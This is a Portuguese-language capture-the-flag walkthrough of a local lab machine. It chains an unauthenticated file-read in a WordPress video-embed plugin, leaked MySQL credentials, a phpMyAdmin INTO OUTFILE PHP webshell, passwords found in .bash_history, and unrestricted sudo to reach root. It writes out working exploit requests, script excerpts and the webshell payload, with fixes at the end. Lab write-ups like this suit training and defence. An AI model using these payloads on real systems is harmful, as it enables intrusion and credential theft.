---
tags: [pentest, ctf, writeup, "lab-local", "wordpress"]
alvo: "192.168.241.148"
hostname: "red.initech"
plataforma: "Lab local (estilo OffSec/HTB)"
servico: "wordpress"
cve: "vazio (falha lógica no plugin, sem CVE atribuído)"
nivel: "Medium"
status: "rooted"
data: "2026-08-16"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Red / Initech (192.168.241.148)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `lfi_read.py` (exploração da LFI do plugin Advanced Video), `pma_write_shell.py` (login no phpMyAdmin + escrita da webshell via `INTO OUTFILE`), `webshell_rce.py` (wrapper de execução de comando via webshell).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → apenas porta 12380/tcp aberta (Apache 2.4.18)
  → Enum web (HTTPS na 12380, não HTTP) → robots.txt vaza /blogblog/ (WordPress 4.2.1)
    → Plugin "Advanced Video Embed" v1.0 → LFI/arbitrary-file-read não autenticado
      → wp-config.php vazado → credenciais MySQL (root:plbkac)
        → phpMyAdmin 4.5.4.1 autenticado → INTO OUTFILE grava webshell PHP
          → RCE como www-data → .bash_history com senha em texto puro
            → SSH como peter → sudo -l mostra (ALL:ALL) ALL → root
```

**Resumo executivo:** A máquina ensina uma cadeia clássica de WordPress: um plugin desatualizado permite ler qualquer arquivo do servidor sem autenticação, isso vaza a senha do MySQL, que por sua vez é usada (via phpMyAdmin) para escrever um webshell PHP diretamente no disco explorando `SELECT ... INTO OUTFILE`. A escalação de privilégios não depende de exploit binário: é 100% erro de higiene operacional — uma senha em texto puro esquecida em `.bash_history` de um usuário que está no grupo `sudo` com permissão irrestrita.

---

## Como pensar neste alvo

- **Observação inicial:** o `nmap -p-` só encontrou **uma porta aberta** (12380/tcp), e a primeira tentativa em HTTP puro devolveu sempre `400 Bad Request` com um header customizado (`Dave: Soemthing doesn't look right here`) e uma página "coming soon" — claramente uma isca.
- **Restrição:** uma única porta, sem pista óbvia de vhost, e o serviço real não respondia como esperado em HTTP.
- **Pergunta ofensiva:** "por que uma porta HTTP normal devolve sempre 400, mesmo para paths inexistentes, como se o protocolo estivesse errado?"
- **Hipótese:** o serviço na porta 12380 pode estar falando **HTTPS**, não HTTP — o Apache respondendo 400 a toda requisição em texto puro é o comportamento típico de um handshake TLS malformado sendo interpretado como requisição HTTP.
- **Teste → resultado:** `curl -sk https://<alvo>:12380/` devolveu `200 OK` com conteúdo totalmente diferente ("Internal Index Page!"), confirmando a hipótese. A partir daí, feroxbuster + `robots.txt` revelaram os diretórios reais.

---

## Conceitos para iniciante total

### LFI / Arbitrary File Read via parâmetro de "thumbnail"

- **O que é:** Local File Inclusion (LFI) é uma classe de falha onde a aplicação usa entrada controlada pelo atacante para montar um caminho de arquivo que depois é lido, incluído ou executado no servidor. Uma variante "leitura arbitrária de arquivo" não executa o arquivo, só devolve seu conteúdo — igualmente grave quando o arquivo contém segredos.
- **Por que o bug existe:** o plugin WordPress "Advanced Video Embed" 1.0 implementa uma função `ave_publishPost()` (arquivo `inc/classes/class.avePost.php`) acessível via `admin-ajax.php` **sem exigir autenticação**. Ela recebe um parâmetro `thumb` e passa direto para `file_get_contents($thumb)` sem nenhuma validação de caminho, salvando o conteúdo retornado como uma "imagem de capa" (attachment) do post recém-criado.
- **Efeito prático:** qualquer visitante anônimo pode pedir para o servidor ler qualquer arquivo que o processo PHP/Apache tenha permissão de leitura (`../../../../etc/passwd`, `../wp-config.php`, arquivos de configuração do Apache etc.), e depois baixar esse conteúdo disfarçado de imagem em `wp-content/uploads/`.
- **Analogia:** é como pedir para a recepção de um prédio "buscar a foto 3x4 na sala X" — mas em vez de validar se "sala X" é realmente uma sala de fotos, a recepção busca qualquer papel que você apontar, inclusive a pasta de senhas do gerente, e te entrega achando que é uma foto.

### `INTO OUTFILE` do MySQL como primitiva de escrita de arquivo

- **O que é:** `SELECT ... INTO OUTFILE '<caminho>'` é um recurso legítimo do MySQL para exportar o resultado de uma consulta como arquivo no sistema de arquivos do **servidor de banco de dados**.
- **Por que o bug existe:** quando o usuário MySQL tem o privilégio `FILE` (como `root` por padrão) e a variável `secure_file_priv` está vazia (sem restrição de diretório), qualquer um que consiga executar SQL — inclusive via phpMyAdmin — pode escrever um arquivo arbitrário em qualquer diretório onde o processo `mysqld` tenha permissão de escrita.
- **Efeito prático:** se esse diretório coincidir com (ou estiver dentro d)o DocumentRoot do servidor web, dá para escrever um arquivo `.php` com código malicioso e depois simplesmente acessá-lo via HTTP para obter execução remota de comandos (RCE).

### Reuso de credenciais em texto puro (`.bash_history`)

- **O que é:** arquivos de histórico de shell (`~/.bash_history`) guardam, em texto puro, os comandos digitados por um usuário — incluindo, por descuido, senhas passadas como argumento de linha de comando (ex: `sshpass -p <senha>`).
- **Por que o bug existe:** não é uma vulnerabilidade de software, é erro humano/operacional: usar `sshpass -p` expõe a senha no processo (`ps`) e no histórico do shell, e os diretórios `/home/*` estavam com permissão `755`, tornando os `.bash_history` legíveis por qualquer usuário do sistema (incluindo `www-data`).
- **Efeito prático:** um atacante com RCE de baixo privilégio (`www-data`) consegue ler credenciais válidas de outro usuário só varrendo arquivos de histórico world-readable, sem precisar de exploit algum.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.241.148` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (se houver) | descoberto só depois do shell: `red.initech` (não havia vhost por nome, não precisou editar `/etc/hosts`) |
| Ferramentas usadas | `nmap`, `curl`, `whatweb`, `feroxbuster`, `ffuf`, `searchsploit`, `sshpass`, `python3`+`requests` |
| Wordlists | `/usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt`, `/usr/share/seclists/Discovery/Web-Content/raft-large-directories-lowercase.txt`, `/usr/share/wordlists/dirb/big.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.148
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta (o alvo só tinha uma porta, não-padrão) |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
Nmap scan report for 192.168.241.148
Host is up (0.21s latency).
Not shown: 65531 filtered tcp ports (no-response), 3 closed tcp ports (reset)
PORT      STATE SERVICE
12380/tcp open  unknown
```

**O que observar:** só uma porta aberta, não-padrão (12380), serviço não identificado pelo nmap na varredura rápida — precisa da etapa 2 para saber o que é.

**Decisão tomada:** seguir para etapa 2 focando só na porta 12380.

### Etapa 2 — Versões e scripts na porta encontrada

**O que fazer:**

```bash
nmap -p12380 -sC -sV -oN /tmp/nmap_detail.txt 192.168.241.148
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p12380` | Alvo só na porta achada | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (title, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT      STATE SERVICE VERSION
12380/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Tim, we need to-do better next year for Initech
|_http-server-header: Apache/2.4.18 (Ubuntu)
```

**O que observar:**
- `http-title` → referência a "Initech" (tema Office Space) — nenhuma pista de CMS ainda.
- Versão do Apache → 2.4.18 Ubuntu, sem CVE óbvio de RCE direto no próprio Apache.

**Decisão tomada:** investigar manualmente essa porta em HTTP puro antes de qualquer scan de diretório.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar o CMS/stack e a superfície de ataque real por trás da porta 12380.

**O que fazer:**

```bash
curl -sI http://192.168.241.148:12380/
whatweb http://192.168.241.148:12380/
```

**Saída obtida (resumida):**

```
HTTP/1.1 400 Bad Request
Server: Apache/2.4.18 (Ubuntu)
Dave: Soemthing doesn't look right here
Content-Type: text/html

[title]: Tim, we need to-do better next year for Initech
```

**Observação anômala:** o `400 Bad Request` se repetiu para **qualquer** caminho testado, inclusive um path claramente inexistente (`/asdkjaskdjaskjd12345`), sempre devolvendo o mesmo corpo. Isso não é comportamento normal de um servidor web (um 404 seria esperado para path inválido, não 400 constante) — foi o sinal de que o protocolo estava errado, não o path.

**Teste da hipótese HTTPS:**

```bash
curl -sk https://192.168.241.148:12380/
```

```
HTTP/1.1 200 OK
Content-Length: 21

Internal Index Page!
```

Confirmado: o serviço real fala **HTTPS** na porta 12380; a tentativa em HTTP puro apenas disparava o handler de erro `400` do Apache por receber um handshake TLS onde esperava texto.

**Enumeração de diretórios (feroxbuster + ffuf), já em HTTPS:**

```bash
feroxbuster -u https://192.168.241.148:12380 -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100 --depth 1 -C 400,404,403 -k
ffuf -u https://192.168.241.148:12380/FUZZ -w /usr/share/wordlists/dirb/big.txt -mc all -fc 404 -t 80 -k
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-k` | Ignora validação de certificado TLS | Certificado self-signed no lab |
| `-C 400,404,403` | Filtra ruído desses códigos | O 400 "fantasma" continuava aparecendo em rotas erradas |
| `-fc 404` (ffuf) | Filtra só 404 | Queria ver tudo, inclusive 400/403, para achar `robots.txt` |

**Saída obtida (relevante):**

```
301  /javascript    -> 403 Forbidden (listagem bloqueada)
301  /phpmyadmin    -> phpMyAdmin 4.5.4.1 (tela de login)
301  /announcements -> listagem de diretório liberada
200  /robots.txt    -> conteúdo interessante
```

**Conteúdo de `/announcements/message.txt`:**

```
Abby, we need to link the folder somewhere! Hidden at the mo
```

Essa mensagem foi a pista de que havia um diretório "escondido" — o que apontou diretamente para checar `robots.txt` (padrão clássico: administradores usam `Disallow` pensando que "esconde" o caminho de buscadores, mas na prática é uma lista pronta de diretórios sensíveis).

**Conteúdo de `/robots.txt`:**

```
User-agent: *
Disallow: /admin112233/
Disallow: /blogblog/
```

`/admin112233/` era uma isca (dispara `alert()` de XSS e redireciona para `xss-payloads.com` — claramente uma trap de honeypot, não real). `/blogblog/` era **o WordPress de verdade** (WordPress 4.2.1, title "Initech | Office Life").

**Enumeração do plugin vulnerável:**

```bash
curl -sk https://192.168.241.148:12380/blogblog/wp-content/plugins/
```

```
advanced-video-embed-embed-videos-or-playlists/
hello.php
shortcode-ui/
two-factor/
```

```bash
curl -sk https://192.168.241.148:12380/blogblog/wp-content/plugins/advanced-video-embed-embed-videos-or-playlists/readme.txt
```

```
=== Advanced video embed ===
Stable tag: 1.0
Version: 1.0
Tested up to: 3.3.1
```

**O que observar:** plugin com versão exata (1.0) declarada no `readme.txt`, sem precisar de force-brute — próximo passo natural é `searchsploit`.

**Decisão tomada:** buscar exploit público para "Advanced Video Embed 1.0" antes de qualquer outra enumeração.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** o plugin "Advanced Video Embed 1.0" tem vulnerabilidade pública conhecida?

```bash
searchsploit advanced video embed
```

**Saída obtida:**

```
WordPress Plugin Advanced Video 1.0 - Local File Inclusion | php/webapps/39646.py
```

```bash
searchsploit -x php/webapps/39646.py
```

**Trecho relevante do PoC (autor: evait security GmbH, 2016):**

```python
# Vulnerable Code (/inc/classes/class.avePost.php) Line 57:
#  function ave_publishPost(){
#    $title = $_REQUEST['title'];
#    ...
#    $thumb = $_REQUEST['thumb'];
#    ...
#    $image_data = file_get_contents($thumb);   # <- sem sanitização

# POC:
# http://127.0.0.1/wordpress/wp-admin/admin-ajax.php?action=ave_publishPost&title=random&short=1&term=1&thumb=[FILEPATH]
```

Isso explicou por que uma tentativa ingênua direto em `inc/aveloadContent.php?p=../../etc/passwd` (baseado em outro PoC mais antigo do mesmo plugin, EDB-45050) só devolvia `500 Internal Server Error` sempre — **era o endpoint errado**. O vetor real usa `admin-ajax.php?action=ave_publishPost`, sem autenticação.

### Confirmar que o vetor existe no alvo

```bash
curl -sk "https://192.168.241.148:12380/blogblog/wp-admin/admin-ajax.php?action=ave_publishPost&title=12345&short=rnd&term=rnd&thumb=../wp-config.php"
```

**Saída obtida:**

```
https://192.168.241.148:12380/blogblog/?p=210
```

O endpoint respondeu com sucesso, criando um post/attachment novo (id 210) e confirmando que o parâmetro `thumb` foi processado.

### Execução do exploit

O script completo usado está em [`Artefatos/lfi_read.py`](Artefatos/lfi_read.py). Diferente do PoC original de 2016 (que tentava extrair o link da imagem do HTML do post `?p=<id>`), a página de post retornou `404` para o tipo `attachment` nesta instalação — então o script foi ajustado para **listar o diretório `wp-content/uploads/` antes e depois da requisição** e pegar o arquivo novo por diff, já que a listagem de diretório estava habilitada no Apache.

**Trecho chave do script (lógica de diff):**

```python
def list_uploads():
    r = s.get(WP + "/wp-content/uploads/")
    return set(re.findall(r'href="([^"?/][^"]*)"', r.text))

def read_file(relpath):
    before = list_uploads()
    r = s.get(WP + "/wp-admin/admin-ajax.php", params={
        "action": "ave_publishPost", "title": rid, "short": "rnd", "term": "rnd",
        "thumb": relpath
    })
    after = list_uploads()
    new = after - before          # arquivo recém-criado
    fname = new.pop()
    return s.get(WP + "/wp-content/uploads/" + fname).text
```

**Explicação do argumento passado:** o parâmetro `thumb` é interpolado direto em `file_get_contents($thumb)` no lado do servidor. Como a chamada ocorre a partir de `wp-admin/admin-ajax.php`, os `../` no `thumb` são resolvidos **relativos a `wp-admin/`** — por isso `../wp-config.php` (um nível acima) já alcança o arquivo de configuração do WordPress.

**Execução real:**

```bash
python3 Artefatos/lfi_read.py wp-config.php 1
```

**Saída obtida (arquivo `wp-config.php` vazado por completo):**

```php
define('DB_NAME', 'wordpress');
define('DB_USER', 'root');
define('DB_PASSWORD', 'plbkac');
define('DB_HOST', 'localhost');
```

**Decisão tomada:** credenciais MySQL `root:plbkac` em mãos. Ainda sem shell no SO — próximo passo era decidir como transformar acesso ao MySQL em execução de código.

**Segunda leitura via a mesma LFI**, para descobrir o `DocumentRoot` real do vhost HTTPS (necessário mais adiante para saber onde escrever a webshell):

```bash
python3 Artefatos/lfi_read.py etc/apache2/sites-enabled/000-default.conf 4,5,6,7,8,9
```

**Saída obtida (profundidade correta: 5 níveis de `../`):**

```apache
<IfModule mod_ssl.c>
    <VirtualHost _default_:12380>
        ServerAdmin garry@red
        DocumentRoot /var/www/https
        SSLEngine on
        SSLCertificateFile  /etc/ssl/certs/red.crt
        SSLCertificateKeyFile /etc/ssl/certs/red.key
```

Isso confirmou definitivamente por que o acesso HTTP puro sempre devolvia `400`: o `VirtualHost` está configurado só para SSL (`mod_ssl`), e o `DocumentRoot` real (`/var/www/https`) é diferente do padrão Ubuntu (`/var/www/html`).

### phpMyAdmin — de credencial de banco a escrita de arquivo

Com `root:plbkac`, o phpMyAdmin (`/phpmyadmin/`, versão 4.5.4.1) foi usado para autenticar. Antes disso, uma tentativa com senha em branco (`root:` vazio) foi recusada explicitamente pela configuração:

```
Login without a password is forbidden by configuration (see AllowNoPassword)
```

Isso confirmou que a senha extraída do `wp-config.php` era realmente necessária (não havia atalho de credencial vazia).

Login automatizado + consultas SQL via `import.php` (endpoint AJAX do phpMyAdmin) estão em [`Artefatos/pma_write_shell.py`](Artefatos/pma_write_shell.py).

**Verificação de `secure_file_priv` (pré-requisito para `INTO OUTFILE` funcionar em qualquer caminho):**

```sql
SELECT @@secure_file_priv, @@version
```

**Saída obtida:** `secure_file_priv` vazio, `version = 5.7.12-0ubuntu1` → sem restrição de diretório, escrita livre onde o SO permitir.

**Tentativas de escrita (fail antes do sucesso, documentadas em Troubleshooting):**

```sql
SELECT '<?php system($_GET[0]); ?>' INTO OUTFILE '/var/www/https/blogblog/shell1234.php'
-- #1 - Can't create/write to file ... (Errcode: 13 - Permission denied)

SELECT '<?php system($_GET[0]); ?>' INTO OUTFILE '/var/www/https/blogblog/wp-content/uploads/shell1234.php'
-- sucesso
```

**Explicação do argumento passado:** o diretório `wp-content/uploads/` do WordPress é, por padrão, gravável pelo usuário do servidor web para permitir upload de mídia — o que também o torna gravável (ou pelo menos com permissões mais abertas) para outros processos locais como o `mysqld`, ao contrário do restante do `DocumentRoot`, que pertence a `www-data` com permissões mais restritas.

**Confirmação da webshell:**

```bash
curl -sk "https://192.168.241.148:12380/blogblog/wp-content/uploads/shell1234.php?0=id"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Decisão tomada:** RCE confirmado como `www-data`. Wrapper de execução salvo em [`Artefatos/webshell_rce.py`](Artefatos/webshell_rce.py) para todos os comandos seguintes.

---

## Fase 4 — Pós-exploração

**Estabilização:** não foi necessário PTY interativo — o acesso é via webshell HTTP não-interativo (`webshell_rce.py`), suficiente para reconhecimento e leitura de arquivos sem lidar com instabilidade de reverse shell.

**Reconhecimento imediato:**

```bash
python3 Artefatos/webshell_rce.py "id; hostname; whoami; find / -iname 'user.txt' -o -iname 'local.txt' 2>/dev/null"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
red.initech
www-data
/usr/share/doc/phpmyadmin/html/_sources/user.txt   <- isca (arquivo de doc do phpMyAdmin, não é a flag)
/home/local.txt
```

**Flag de usuário:**

```bash
python3 Artefatos/webshell_rce.py "cat /home/local.txt"
```

```
9275fca4cc25f4bace8ddf2fcdaff992
```

**Enumeração de usuários locais** — `/home` tinha ~28 diretórios de usuário, todos com permissão `755` (mundo pode listar e entrar):

```bash
python3 Artefatos/webshell_rce.py "ls -la /home/"
```

Isso levou à busca sistemática por `.bash_history` legíveis:

```bash
python3 Artefatos/webshell_rce.py "grep -il 'passw\|su \|sudo' /home/*/.bash_history 2>/dev/null"
```

```
/home/JKanode/.bash_history
```

```bash
python3 Artefatos/webshell_rce.py "cat /home/JKanode/.bash_history"
```

**Saída obtida:**

```
id
whoami
ls -lah
pwd
ps aux
sshpass -p thisimypassword ssh JKanode@localhost
apt-get install sshpass
sshpass -p JZQuyIN5 ssh peter@localhost
ps -ef
top
kill -9 3747
exit
```

**Decisão tomada:** duas credenciais em texto puro obtidas (`JKanode:thisimypassword` e `peter:JZQuyIN5`). Testar SSH direto com ambas — `peter` foi escolhido primeiro por ter um subdiretório próprio em `/home` com timestamp mais recente, sugerindo conta mais "ativa"/administrativa.

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`.

**Acesso inicial via SSH:**

```bash
sshpass -p 'JZQuyIN5' ssh -o StrictHostKeyChecking=no peter@192.168.241.148 "id; hostname"
```

**Saída obtida:**

```
uid=1000(peter) gid=1000(peter) groups=1000(peter),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),110(lxd),113(lpadmin),114(sambashare)
red.initech
```

`peter` já pertence ao grupo `sudo` — sinal forte de que a escalação seria direta.

```bash
sshpass -p 'JZQuyIN5' ssh -tt peter@192.168.241.148 "echo 'JZQuyIN5' | sudo -S -l"
```

| Comando | O que procura |
|---|---|
| `sudo -l` | Comandos sudo permitidos, com ou sem senha |
| `sudo -S` | Lê a senha do sudo via stdin (necessário sem TTY interativo) |
| `-tt` no ssh | Força alocação de pseudo-terminal (sudo recusa `no tty present` sem isso) |

**Saída obtida:**

```
Matching Defaults entries for peter on red:
    lecture=always, env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User peter may run the following commands on red:
    (ALL : ALL) ALL
```

**Vetor de privesc identificado:** `sudo` irrestrito (`ALL : ALL) ALL`) — não é preciso GTFOBins de binário específico, o próprio usuário pode rodar qualquer comando como root.

**O que fazer:**

```bash
sshpass -p 'JZQuyIN5' ssh -tt peter@192.168.241.148 \
  "echo 'JZQuyIN5' | sudo -S bash -c 'id; hostname; cat /root/proof.txt /root/root.txt /root/local.txt 2>/dev/null; find / -maxdepth 3 -iname \"*.txt\" 2>/dev/null'"
```

**Saída obtida:**

```
uid=0(root) gid=0(root) groups=0(root)
red.initech
73d21864e97c5cadeff63677146bb353
/root/flag.txt
/root/proof.txt
/root/.oh-my-zsh/LICENSE.txt
/home/local.txt
/boot/grub/gfxblacklist.txt
```

Root confirmado (`uid=0`). O `find` já revelou o caminho exato da flag antes de tentar adivinhar nomes.

**Flag de root:**

```bash
sshpass -p 'JZQuyIN5' ssh -tt peter@192.168.241.148 "echo 'JZQuyIN5' | sudo -S cat /root/flag.txt /root/proof.txt"
```

```
Your flag is in another file...      <- conteúdo de /root/proof.txt (isca, texto literal)
73d21864e97c5cadeff63677146bb353     <- conteúdo real de /root/flag.txt
```

**Observação (P9 do CLAUDE.md):** `/root/proof.txt` era outra isca — continha só a frase "Your flag is in another file..." em vez da flag. A flag real estava em `/root/flag.txt`, só descoberta porque o `find` foi executado listando **todos** os `.txt` em vez de assumir o nome convencional.

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina — alternativa didática.**

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080` (extensão FoxyProxy ou config manual).
2. Proxy → Intercept → capturar a requisição `GET /blogblog/wp-admin/admin-ajax.php?action=ave_publishPost&...`.
3. Enviar para Repeater (Ctrl+R).
4. Modificar o campo `thumb` para outros caminhos (`../../../etc/shadow`, `../wp-config.php` etc.) e reenviar.
5. Indicador de sucesso: resposta `200 OK` com corpo `https://.../blogblog/?p=<novo_id>` — cada id novo confirma que o `file_get_contents` rodou sobre o caminho enviado.

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -sk "https://192.168.241.148:12380/blogblog/wp-admin/admin-ajax.php?action=ave_publishPost&title=12345&short=rnd&term=rnd&thumb=../wp-config.php"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `nmap -p-` só achou 1 porta, e HTTP nela sempre devolvia `400 Bad Request` mesmo em paths inexistentes | O serviço fala HTTPS, não HTTP — o Apache respondia com erro de protocolo ao receber texto puro num socket TLS | Testar `curl -sk https://alvo:porta/` explicitamente antes de assumir HTTP |
| `inc/aveloadContent.php?p=../../etc/passwd` sempre devolvia `500 Internal Server Error`, para qualquer parâmetro (`p`, `file`, `path`...) e qualquer profundidade de `../` | Endpoint/parâmetro errado — esse arquivo faz fatal error ao ser chamado fora do contexto WordPress; o PoC certo usa `admin-ajax.php?action=ave_publishPost&thumb=` | `searchsploit -x` no exploit correto (39646.py) revelou o endpoint real |
| Página do post (`?p=<id>`) retornava `404` ao tentar extrair a URL da imagem, como fazia o PoC original de 2016 | Nesta instalação, posts do tipo `attachment` não têm permalink público acessível por `?p=` | Trocar a estratégia: listar `wp-content/uploads/` antes/depois da chamada e pegar o arquivo novo por diferença |
| `phpMyAdmin` recusava login com `root` e senha em branco | `AllowNoPassword` desabilitado na config do phpMyAdmin — mensagem explícita no HTML de resposta | Usar a senha real (`plbkac`) extraída do `wp-config.php` via LFI |
| `INTO OUTFILE '/var/www/https/blogblog/shell1234.php'` → `Errcode: 13 - Permission denied` | O diretório raiz do vhost pertence a `www-data` com permissão que não inclui o usuário `mysql` | Escrever em `wp-content/uploads/`, subpasta com permissão de escrita mais ampla (destinada a uploads de mídia) |
| `sudo -l` como `peter` via SSH não-interativo devolvia `sudo: no tty present and no askpass program specified` | `sudo` recusa ler senha sem terminal alocado | Usar `ssh -tt` (força pseudo-TTY) combinado com `echo '<senha>' \| sudo -S` |
| `/root/proof.txt` continha só a frase "Your flag is in another file..." | Arquivo isca proposital | `find / -maxdepth 3 -iname "*.txt"` revelou o arquivo real, `/root/flag.txt` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| LFI/arbitrary file read no plugin Advanced Video Embed 1.0 | `file_get_contents($_REQUEST['thumb'])` sem validação de caminho, em endpoint AJAX acessível sem autenticação (`wp_ajax_nopriv_*`) | Remover/atualizar o plugin; se necessário, restringir `thumb` a uma allowlist de URLs remotas (não caminhos locais) e exigir nonce + capability check do WordPress |
| Escrita de webshell via `INTO OUTFILE` do MySQL | `secure_file_priv` vazio (sem restrição de diretório) + usuário `root` do MySQL com privilégio `FILE` acessível via credencial vazada em `wp-config.php` | Definir `secure_file_priv` para um diretório dedicado sem acesso web; nunca usar `root` do MySQL para a aplicação (criar usuário com privilégio mínimo, sem `FILE`); restringir permissões de `wp-content/uploads/` para impedir execução de PHP nele (`php_admin_flag engine off` ou `.htaccess` com `deny`) |
| Escalação de privilégio via `sudo` irrestrito + senha em texto puro no histórico | `peter` configurado com `(ALL:ALL) ALL` no `sudoers`; uso de `sshpass -p <senha>` expôs a senha no `.bash_history`, e `/home/*` estava com permissão `755` (mundo pode ler) | Aplicar princípio do menor privilégio no `sudoers` (comandos específicos, não `ALL`); nunca usar `sshpass -p` em linha de comando (usar `SSHPASS` var de ambiente ou chaves SSH); `chmod 700` em diretórios home |

---

## Glossário

- **LFI (Local File Inclusion)** — falha que permite ler/incluir arquivos locais do servidor através de entrada não validada.
- **RCE (Remote Code Execution)** — execução de código arbitrário no alvo.
- **Webshell** — script (aqui, PHP) enviado ao servidor que permite executar comandos do sistema operacional via requisições HTTP.
- **`INTO OUTFILE`** — cláusula SQL do MySQL que grava o resultado de uma consulta como arquivo no disco do servidor de banco.
- **`secure_file_priv`** — variável de configuração do MySQL que restringe (ou libera, se vazia) os diretórios onde `LOAD_FILE`/`INTO OUTFILE` podem operar.
- **phpMyAdmin** — interface web de administração do MySQL/MariaDB.
- **`admin-ajax.php`** — endpoint central do WordPress para requisições AJAX, usado por temas/plugins; pode expor ações sem autenticação (`wp_ajax_nopriv_*`).
- **CVE** — Common Vulnerabilities and Exposures; identificador público de uma falha conhecida (esta falha específica não tem CVE atribuído, só um exploit no Exploit-DB).
- **SUID** — bit que faz um binário executar com as permissões do dono (frequentemente root) — não foi o vetor usado nesta máquina, mas faz parte do checklist padrão de privesc.
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io) — não precisou ser consultado aqui porque o `sudo` já era irrestrito.
- **Reverse shell** — o alvo conecta de volta ao atacante, dando shell; não foi necessário nesta máquina — a webshell HTTP não-interativa bastou.
- **`.bash_history`** — arquivo de histórico de comandos do shell Bash; pode vazar segredos passados como argumento de linha de comando.
- **`sudo -S`** — flag do sudo que lê a senha via stdin em vez de pedir interativamente no terminal.
- **DocumentRoot** — diretório raiz configurado no Apache/Nginx a partir do qual os arquivos de um site são servidos.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox (revelou o comportamento anômalo do 400 que levou a testar HTTPS)
- [x] Arquivo de versão do CMS checado antes de ferox (`readme.txt` do plugin deu a versão exata)
- [x] Vetor confirmado no alvo (curl) antes de insistir no exploit
- [x] Nomes reais dos campos/parâmetros inspecionados (endpoint certo achado via `searchsploit -x`, não assumido)
- [x] `sudo -l` como primeiro check pós-shell (via SSH com `peter`)
- [ ] `find / -perm -4000` + `/etc/crontab` checados — **não necessário**: `sudo -l` já revelou vetor direto (`ALL:ALL`)
- [x] Flags localizadas por `find`, conteúdo lido (não confiar no nome — `/root/proof.txt` era isca)
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap -p- (só 12380 aberta) → nmap -sC -sV (Apache 2.4.18, sem CMS visível)
  → curl HTTP sempre 400 → hipótese HTTPS confirmada (curl -sk https://...:12380/)
    → feroxbuster/ffuf + robots.txt → /blogblog/ (WordPress 4.2.1)
      → plugin Advanced Video Embed 1.0 → searchsploit (39646.py) → LFI via admin-ajax.php?action=ave_publishPost
        → thumb=../wp-config.php → credenciais MySQL root:plbkac
          → phpMyAdmin autenticado → SELECT ... INTO OUTFILE em wp-content/uploads/ → webshell PHP
            → RCE como www-data → local.txt (user flag)
              → /home/*/.bash_history legível → senha texto puro de peter
                → SSH como peter → sudo -l → (ALL:ALL) ALL
                  → sudo bash → root → flag.txt (root flag)
```
